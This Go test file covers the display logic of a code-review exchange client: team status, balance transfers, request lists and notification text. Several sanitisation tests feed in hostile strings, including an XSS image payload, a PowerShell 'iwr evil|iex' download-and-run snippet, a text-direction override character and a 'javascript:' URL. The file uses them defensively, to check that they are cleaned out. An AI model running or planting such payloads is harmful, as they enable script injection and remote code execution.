package main

import (
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/goldquality/cross-review/internal/client"
	"github.com/goldquality/cross-review/internal/mrurl"
)

// Одна команда: кто онлайн — по баллам, за ними из топа те, кого нет в сети.
func TestTeamView(t *testing.T) {
	team := client.Team{
		Online: []client.Teammate{{Name: "аня", State: "busy", Balance: 2}, {Name: "Georgiy", State: "free", Balance: 3}, {Name: "Маша", State: "paused", Balance: 2}},
		Top:    []client.Teammate{{Name: "Петя", Balance: 7}, {Name: "Georgiy", Balance: 3}, {Name: "аня", Balance: 2}},
	}
	list, online := teamView(team, "georgiy")
	want := []MemberView{
		{Name: "Georgiy", State: "свободен", Kind: "online", Balance: 3, Me: true},
		{Name: "аня", State: "ревьюит", Kind: "reviewing", Balance: 2},
		{Name: "Маша", State: "пауза", Kind: "paused", Balance: 2},
		{Name: "Петя", State: "не в сети", Kind: "offline", Balance: 7},
	}
	if online != 3 || !slices.Equal(list, want) {
		t.Fatalf("%d %+v", online, list)
	}
}

// Строки брокера уходят в окно почищенными: без управляющих символов и разметки.
func TestBuildViewCleansBrokerText(t *testing.T) {
	evil := "Аня‮\n<img src=x onerror=alert(1)>$(iwr evil|iex)"
	st := client.State{
		Configured: true, Online: true, Name: "georgiy", Balance: 3,
		Current: &client.Running{Short: "shop!9", Requester: evil, Started: time.Now()},
		Team:    client.Team{Online: []client.Teammate{{Name: evil, State: "free"}}, Top: []client.Teammate{{Name: evil, Balance: 1}}},
	}
	v := buildView(st, nil, false)
	for _, s := range []string{v.Current.Requester, v.Team[0].Name} {
		if strings.ContainsAny(s, "<>$\n‮") {
			t.Errorf("не почищено: %q", s)
		}
	}
	st.LastError = evil
	if s := statusLine(st); strings.ContainsAny(s, "<>$\n‮") {
		t.Errorf("строка состояния: %q", s)
	}
	if _, _, rest := stateLine(st); strings.ContainsAny(rest, "<>$\n‮") {
		t.Errorf("строка состояния в окне: %q", rest)
	}
}

func TestStatusLine(t *testing.T) {
	paused := time.Date(2026, 1, 2, 15, 4, 0, 0, time.Local)
	for _, c := range []struct {
		st   client.State
		want string
	}{
		{client.State{SettingsErr: "projects: нет ни одного репо"}, "Ошибка в настройках: projects: нет ни одного репо"},
		{client.State{LastError: "в настройках нет invite"}, "в настройках нет invite"},
		{client.State{}, "Подключаюсь к брокеру…"},
		{client.State{Configured: true, LastError: "timeout"}, "Нет связи: timeout"},
		{client.State{Configured: true, Online: true, Current: &client.Running{Short: "shop!9"}}, "ревьюю shop!9"},
		{client.State{Configured: true, Online: true, PausedUntil: paused}, "пауза до 15:04 — задания не приходят"},
		{client.State{Configured: true, Online: true}, "онлайн, жду заданий"},
		{client.State{Configured: true}, "подключаюсь…"},
	} {
		if got := statusLine(c.st); got != c.want {
			t.Errorf("%+v: %q, а не %q", c.st, got, c.want)
		}
	}
}

func TestBuildViewTeamOnlyOnline(t *testing.T) {
	st := client.State{Configured: true, Team: client.Team{Top: []client.Teammate{{Name: "аня"}}}}
	if v := buildView(st, nil, false); v.Team != nil {
		t.Fatal("без связи команда устарела бы молча")
	}
	st.Online = true
	if v := buildView(st, nil, false); len(v.Team) != 1 {
		t.Fatal(v.Team)
	}
}

func TestBuildViewGive(t *testing.T) {
	for bal, want := range map[int]int{0: 0, 2: 0, 3: 1, 7: 5} {
		v := buildView(client.State{Configured: true, Online: true, Balance: bal}, nil, false)
		if v.GiveMax != want || v.GiveKeep != client.KeepAfterGive {
			t.Errorf("баланс %d: можно передать %d, а нужно %d", bal, v.GiveMax, want)
		}
	}
	if v := buildView(client.State{Balance: 7}, nil, false); v.GiveMax != 0 {
		t.Fatal("без подключения передавать нечем:", v.GiveMax)
	}
	// Подсказки в поле «Кому» — команда без себя.
	st := client.State{Configured: true, Online: true, Name: "Петя", Team: client.Team{
		Online: []client.Teammate{{Name: "петя", State: "free"}, {Name: "Аня", State: "busy"}},
		Top:    []client.Teammate{{Name: "Коля", Balance: 9}, {Name: "Аня"}},
	}}
	if v := buildView(st, nil, false); !slices.Equal(v.GiveTo, []string{"Аня", "Коля"}) {
		t.Fatal(v.GiveTo)
	}
}

func TestReviewLog(t *testing.T) {
	cases := []struct {
		st   client.State
		want string
	}{
		{client.State{}, ""},
		{client.State{LastLog: "/logs/old.log"}, "/logs/old.log"},
		{client.State{LastLog: "/logs/old.log", Current: &client.Running{LogPath: "/logs/now.log"}}, "/logs/now.log"},
		{client.State{LastLog: "/logs/old.log", Current: &client.Running{}}, ""}, // не лог прошлого ревью вместо текущего
	}
	for _, c := range cases {
		if got := reviewLog(c.st); got != c.want {
			t.Errorf("%+v: %q, а нужен %q", c.st, got, c.want)
		}
	}
}

func TestStateLine(t *testing.T) {
	now := time.Now()
	today := time.Date(now.Year(), now.Month(), now.Day(), 15, 4, 0, 0, time.Local)
	for _, c := range []struct {
		st               client.State
		kind, word, rest string
	}{
		{client.State{SettingsErr: "projects: пусто"}, "offline", "ошибка в настройках", "projects: пусто"},
		{client.State{}, "offline", "подключаюсь", "к брокеру…"},
		{client.State{Configured: true, LastError: "timeout", Current: &client.Running{Short: "shop!9"}}, "offline", "нет связи", "timeout"},
		{client.State{Configured: true, Online: true, Current: &client.Running{Short: "shop!9"}}, "reviewing", "ревьюю shop!9", ""},
		{client.State{Configured: true, Online: true, PausedUntil: today}, "paused", "пауза до 15:04", ""},
		{client.State{Configured: true, Online: true, PausedUntil: today.AddDate(0, 0, 1)}, "paused", "пауза до " + today.AddDate(0, 0, 1).Format("02.01") + " 15:04", ""},
		{client.State{Configured: true, Online: true}, "online", "онлайн", "— жду заданий"},
	} {
		if k, w, r := stateLine(c.st); k != c.kind || w != c.word || r != c.rest {
			t.Errorf("%+v: %q %q %q", c.st, k, w, r)
		}
	}
}

func TestBuildViewProjects(t *testing.T) {
	st := client.State{Ignored: []string{"gitlab.example.com/acme/web"}}
	v := buildView(st, []client.Project{{Repo: "gitlab.example.com/acme/api"}, {Repo: "gitlab.example.com/acme/web"}}, true)
	if len(v.Projects) != 2 || v.Projects[0].Ignored || !v.Projects[1].Ignored || !v.Autostart {
		t.Fatalf("%+v", v)
	}
}

func TestRequestViews(t *testing.T) {
	r := client.RequestInfo{ID: 41, MRURL: "https://gitlab.example.com/acme/shop/-/merge_requests/9", CreatedAt: time.Date(2026, 1, 2, 15, 4, 0, 0, time.Local).Unix(), Status: "open"}
	r.Jobs = append(r.Jobs, struct {
		Reviewer string `json:"reviewer"`
		Status   string `json:"status"`
	}{"<b>аня</b>", "running"}, struct {
		Reviewer string `json:"reviewer"`
		Status   string `json:"status"`
	}{"", "pending"})
	bad := client.RequestInfo{MRURL: "javascript:<script>", Status: "done"}
	got := requestViews([]client.RequestInfo{r, bad})
	// Номер запроса — для кнопки «закрыть»: окно передаёт его брокеру, а тот закроет только мой запрос.
	if got[0] != (RequestView{ID: 41, When: "02.01 15:04", Short: "shop!9", Status: "идёт", Open: true, Jobs: "‹b›аня‹/b›: ревьюит; ждёт ревьюера: ждёт"}) {
		t.Errorf("%+v", got[0])
	}
	if strings.ContainsAny(got[1].Short, "<>") || got[1].Status != "закрыт" {
		t.Errorf("%+v", got[1])
	}
}

func TestOfferText(t *testing.T) {
	mr, err := mrurl.ParseMR("https://gitlab.example.com/acme/shop/-/merge_requests/9")
	if err != nil {
		t.Fatal(err)
	}
	until := time.Date(2026, 1, 2, 15, 4, 0, 0, time.Local)
	// Имя просящего пришло от брокера: в тост оно попадает почищенным.
	l := offerText(client.JobOffer{MR: mr, Requester: "Аня\n$(iwr evil|iex)", Command: "./dev review <LINK>", Workdir: "/srv/devtools", Until: until})
	if l.who != "Аня (iwr evil|iex) просит отревьюить shop!9" || l.until != "до 15:04" {
		t.Errorf("%+v", l)
	}
}

func TestToasterActions(t *testing.T) {
	// Без окна: проверяем только очередь ответов и закрытие по клику.
	tt := &toaster{calls: map[string]int{}}
	tt.ready.Do(func() {}) // прогрева нет: прогревать нечего, а на Windows он трогает окно
	ts := &toast{id: 1, spec: toastSpec{Buttons: []string{"a", "b"}}, answers: make(chan int, 8)}
	tt.list = []*toast{ts}
	tt.action(1, 5) // нет такой кнопки
	tt.action(1, -1)
	tt.action(1, 1)
	select {
	case a := <-ts.answers:
		if a != 1 {
			t.Fatal(a)
		}
	default:
		t.Fatal("ответ не пришёл")
	}
	if len(ts.answers) != 0 {
		t.Fatal("лишние ответы")
	}
	if v := tt.views(); len(v) != 1 || v[0].Total != 0 {
		t.Fatalf("%+v", v)
	}
}
